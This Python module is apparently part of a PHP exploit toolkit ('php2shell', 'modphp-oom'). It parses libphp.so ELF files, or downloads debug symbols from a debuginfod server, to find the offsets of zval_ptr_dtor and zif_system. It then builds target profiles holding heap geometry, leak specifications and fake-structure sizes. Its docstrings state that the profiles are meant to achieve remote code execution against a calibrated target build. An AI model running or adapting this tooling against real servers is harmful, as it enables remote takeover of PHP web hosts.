"""Extract PHP `libphp.so` symbol offsets (`zval_ptr_dtor`, `zif_system`) from ELF.

Used to build custom `modphp-oom` profiles for non-default PHP builds.
Two methods, zero external pip packages:
1. Direct ELF section parsing (`--libphp /path/to/libphp.so`):
   - `zval_ptr_dtor` is an exported GLOBAL symbol in `.dynsym` (or `.symtab` if present).
   - `zif_system` is a LOCAL symbol; if `.symtab` was stripped we locate it via the
     `basic_functions[]` `zend_function_entry` table entry for `"system"` immediately
     followed by `"passthru"` (32-byte struct entries: fname ptr, handler ptr, ...).
2. GNU Build ID + debuginfod server (`--build-id ...`):
   - Downloads the unstripped debuginfo ELF from a debuginfod HTTP endpoint
     (e.g. https://debuginfod.debian.net) and reads exact `.symtab` offsets.
"""
from __future__ import annotations

import json
import struct
import urllib.request
from pathlib import Path
from typing import Any

_ELF_HDR = struct.Struct("<16sHHIQQQIHHHHHH")
_SHDR = struct.Struct("<IIQQQQIIQQ")


class OffsetError(ValueError):
    pass


def _load_elf(data: bytes) -> tuple[list[dict[str, Any]], list[dict[str, Any]]]:
    if len(data) < _ELF_HDR.size or data[:4] != b"\x7fELF" or data[4] != 2 or data[5] != 1:
        raise OffsetError("Not a 64-bit little-endian ELF file (expected x86_64/aarch64 ELF64).")
    hdr = _ELF_HDR.unpack_from(data, 0)
    shoff, shentsize, shnum, shstrndx = hdr[6], hdr[11], hdr[12], hdr[13]
    if shentsize != _SHDR.size or shnum == 0 or shoff + shnum * shentsize > len(data):
        raise OffsetError("ELF section header table out of range.")
    raw_sh = [_SHDR.unpack_from(data, shoff + i * shentsize) for i in range(shnum)]
    if shstrndx >= len(raw_sh):
        raise OffsetError("Invalid ELF section string table index.")
    str_off, str_size = raw_sh[shstrndx][4], raw_sh[shstrndx][5]
    strtab = data[str_off:str_off + str_size]

    def name_at(n_off: int) -> str:
        end = strtab.find(b"\x00", n_off)
        if end < 0:
            end = len(strtab)
        return strtab[n_off:end].decode("ascii", "replace")

    sections = []
    for s in raw_sh:
        sections.append({
            "name": name_at(s[0]), "type": s[1], "flags": s[2],
            "addr": s[3], "offset": s[4], "size": s[5],
            "link": s[6], "info": s[7], "entsize": s[9],
        })
    phoff, phentsize, phnum = hdr[5], hdr[9], hdr[10]
    segs = []
    for i in range(phnum):
        if phentsize < 56 or phoff + (i + 1) * phentsize > len(data):
            continue
        p_type, p_flags, p_off, p_vaddr, _pa, p_filesz = struct.unpack_from("<IIQQQQ", data, phoff + i * phentsize)
        if p_type == 1:  # PT_LOAD
            segs.append({"vaddr": p_vaddr, "offset": p_off, "filesz": p_filesz, "flags": p_flags})
    return sections, segs


def shsize_bounds(entsize: int, num: int) -> int:
    return entsize * num


def _va_to_off(va: int, segs: list[dict[str, Any]]) -> int | None:
    for seg in segs:
        if seg["vaddr"] <= va < seg["vaddr"] + seg["filesz"]:
            return int(seg["offset"] + (va - seg["vaddr"]))
    return None


def _cstr_at_va(va: int, data: bytes, segs: list[dict[str, Any]], max_len: int = 128) -> str | None:
    off = _va_to_off(va, segs)
    if off is None or off >= len(data):
        return None
    chunk = data[off:off + max_len]
    end = chunk.find(b"\x00")
    if end < 0:
        return None
    try:
        return chunk[:end].decode("ascii")
    except UnicodeDecodeError:
        return None


def _sym_in_table(data: bytes, secs: list[dict[str, Any]], table_name: str,
                  symbol: str) -> int | None:
    tbl = next((s for s in secs if s["name"] == table_name), None)
    if not tbl or tbl["entsize"] < 24:
        return None
    str_sec = secs[tbl["link"]]
    strs = data[str_sec["offset"]:str_sec["offset"] + str_sec["size"]]
    count = tbl["size"] // tbl["entsize"]
    for i in range(count):
        base = tbl["offset"] + i * tbl["entsize"]
        st_name, st_info, _st_other, _st_shndx, st_value, _st_size = struct.unpack_from("<IBBHQQ", data, base)
        end = strs.find(b"\x00", st_name)
        name = strs[st_name:end].decode("ascii", "replace") if 0 <= st_name < len(strs) else ""
        if name == symbol and st_value:
            return int(st_value)
    return None


def extract_offsets_from_bytes(data: bytes) -> dict[str, Any]:
    secs, segs = _load_elf(data)
    zval_ptr_dtor = (_sym_in_table(data, secs, ".symtab", "zval_ptr_dtor")
                     or _sym_in_table(data, secs, ".dynsym", "zval_ptr_dtor"))
    zif_system = _sym_in_table(data, secs, ".symtab", "zif_system")
    method_dtor = ".dynsym"
    method_system = ".symtab"

    if zif_system is None:
        # Find zend_function_entry for "system" followed by entry for "passthru".
        system_ptrs = []
        for sec in secs:
            if sec["name"].startswith(".rodata") or sec["name"] == ".data.rel.ro":
                blob = data[sec["offset"]:sec["offset"] + sec["size"]]
                start = 0
                while True:
                    idx = blob.find(b"system\x00", start)
                    if idx < 0:
                        break
                    # String merging may place "system" as suffix of another literal;
                    # table entry + "passthru" neighbor signature validates uniqueness below.
                    system_ptrs.append(sec["addr"] + idx)
                    start = idx + 1
        text_ranges = [(s["addr"], s["addr"] + s["size"]) for s in secs if (s["flags"] & 0x4)]  # SHF_EXECINSTR
        matches: list[int] = []
        for sec in secs:
            if not (sec["flags"] & 0x2) and not (sec["flags"] & 0x1):  # writable or alloc sections
                continue
            blob = data[sec["offset"]:sec["offset"] + sec["size"]]
            for sva in system_ptrs:
                needle = struct.pack("<Q", sva)
                pos = blob.find(needle)
                while pos >= 0:
                    abs_off = sec["offset"] + pos
                    if abs_off % 8 == 0 and pos + 64 <= len(blob):
                        handler = struct.unpack_from("<Q", blob, pos + 8)[0]
                        next_fname_ptr = struct.unpack_from("<Q", blob, pos + 32)[0]
                        next_handler = struct.unpack_from("<Q", blob, pos + 40)[0]
                        in_text = any(lo <= handler < hi for lo, hi in text_ranges)
                        next_text = any(lo <= next_handler < hi for lo, hi in text_ranges)
                        next_name = _cstr_at_va(next_fname_ptr, data, segs) if next_text else None
                        if in_text and next_name == "passthru":
                            # Compute virtual address of this table entry via PT_LOAD mapping.
                            for seg in segs:
                                if seg["offset"] <= abs_off < seg["offset"] + seg["filesz"]:
                                    entry_va = seg["vaddr"] + (abs_off - seg["offset"])
                                    matches.append(int(handler))
                                    break
                    pos = blob.find(needle, pos + 8)
        if matches:
            # All matching entries should point to the same zif_system function.
            if len(set(matches)) == 1:
                zif_system = matches[0]
                method_system = "zend_function_entry('system')->'passthru' signature"
            else:
                raise OffsetError(f"Ambiguous zif_system candidates from entry table: {[hex(x) for x in set(matches)]}")

    if not zval_ptr_dtor or not zif_system:
        raise OffsetError(
            f"Could not resolve offsets (zval_ptr_dtor={zval_ptr_dtor}, zif_system={zif_system}). "
            "Provide an unstripped libphp.so or use --build-id with debuginfod."
        )
    return {
        "zval_ptr_dtor": hex(zval_ptr_dtor),
        "zif_system": hex(zif_system),
        "zval_ptr_dtor_int": zval_ptr_dtor,
        "zif_system_int": zif_system,
        "methods": {"zval_ptr_dtor": method_dtor, "zif_system": method_system},
    }


def extract_offsets_from_file(path: str) -> dict[str, Any]:
    p = Path(path)
    if not p.is_file():
        raise OffsetError(f"libphp ELF file not found: {path}")
    data = p.read_bytes()
    out = extract_offsets_from_bytes(data)
    import hashlib
    out["file"] = str(p)
    out["sha256"] = hashlib.sha256(data).hexdigest()
    # ELF GNU build-id from PT_NOTE or note section.
    secs, _ = _load_elf(data)
    for sec in secs:
        if sec["name"] == ".note.gnu.build-id":
            raw = data[sec["offset"]:sec["offset"] + sec["size"]]
            if len(raw) >= 16 and struct.unpack_from("<I", raw, 8)[0] == 3:
                nsz = struct.unpack_from("<I", raw, 0)[0]
                didx = 12 + ((nsz + 3) & ~3)
                dsz = struct.unpack_from("<I", raw, 4)[0]
                out["build_id"] = raw[didx:didx + dsz].hex()
    return out


def fetch_offsets_from_debuginfod(build_id: str, server: str = "https://debuginfod.debian.net",
                                 timeout: float = 45.0) -> dict[str, Any]:
    bid = build_id.strip().lower()
    if not bid or any(c not in "0123456789abcdef" for c in bid):
        raise OffsetError("build_id must be a hex string")
    url = f"{server.rstrip('/')}/buildid/{bid}/debuginfo"
    req = urllib.request.Request(url, headers={"User-Agent": "jlf-php2shell-offsets"})
    try:
        with urllib.request.urlopen(req, timeout=timeout) as resp:
            data = resp.read(80 << 20)
    except Exception as exc:
        raise OffsetError(f"debuginfod download failed from {url}: {exc}") from exc
    out = extract_offsets_from_bytes(data)
    out["build_id"] = bid
    out["debuginfod_url"] = url
    return out


def build_custom_profile_json(*, name: str, php_version: str, lib_offsets: dict[str, Any],
                              base_profile: dict[str, Any] | None = None) -> dict[str, Any]:
    """Build a custom profile JSON dict ready to save for `--profile-file`.

    Note: symbol offsets alone are NOT enough for RCE - heap geometry (`s_off`,
    bucket fingerprint) must also match the target build's memory_limit/config.
    Uses the 128M official geometry defaults and marks calibration status clearly.
    """
    p = dict(base_profile or {})
    prof = {
        "name": name,
        "php_version": php_version,
        "sapi": "apache2handler",
        "arch": "x86_64",
        "libphp_sha256": lib_offsets.get("sha256"),
        "build_id": lib_offsets.get("build_id"),
        "dtor_offset": lib_offsets["zval_ptr_dtor"],
        "zif_offset": lib_offsets["zif_system"],
        "ptr_min": p.get("ptr_min", 0x7F0000000000),
        "ptr_max": p.get("ptr_max", 0x7FFFFFFFFFFF),
        "delta_min": p.get("delta_min", 0x1A00000),
        "delta_max": p.get("delta_max", 0x1F00000),
        "s_off": p.get("s_off", 0xF8398),
        "main_bucket_count": p.get("main_bucket_count", 87),
        "leak_spec": p.get("leak_spec", ",".join(["G:511:0x137"] * 14 + ["G:400:0x137", "G:511:0x137", "X:900"])),
        "fake_len": p.get("fake_len", 0xC8000),
        "calibration_note": (
            "Symbol offsets extracted from the specified libphp.so. Heap offsets (s_off/leak_spec) "
            "inherit 128M official 8.4.26 geometry and MUST be calibrated/verified against the actual "
            "target build and memory_limit before expecting RCE; mismatches fail closed (no fake RCE)."
        ),
    }
    return prof
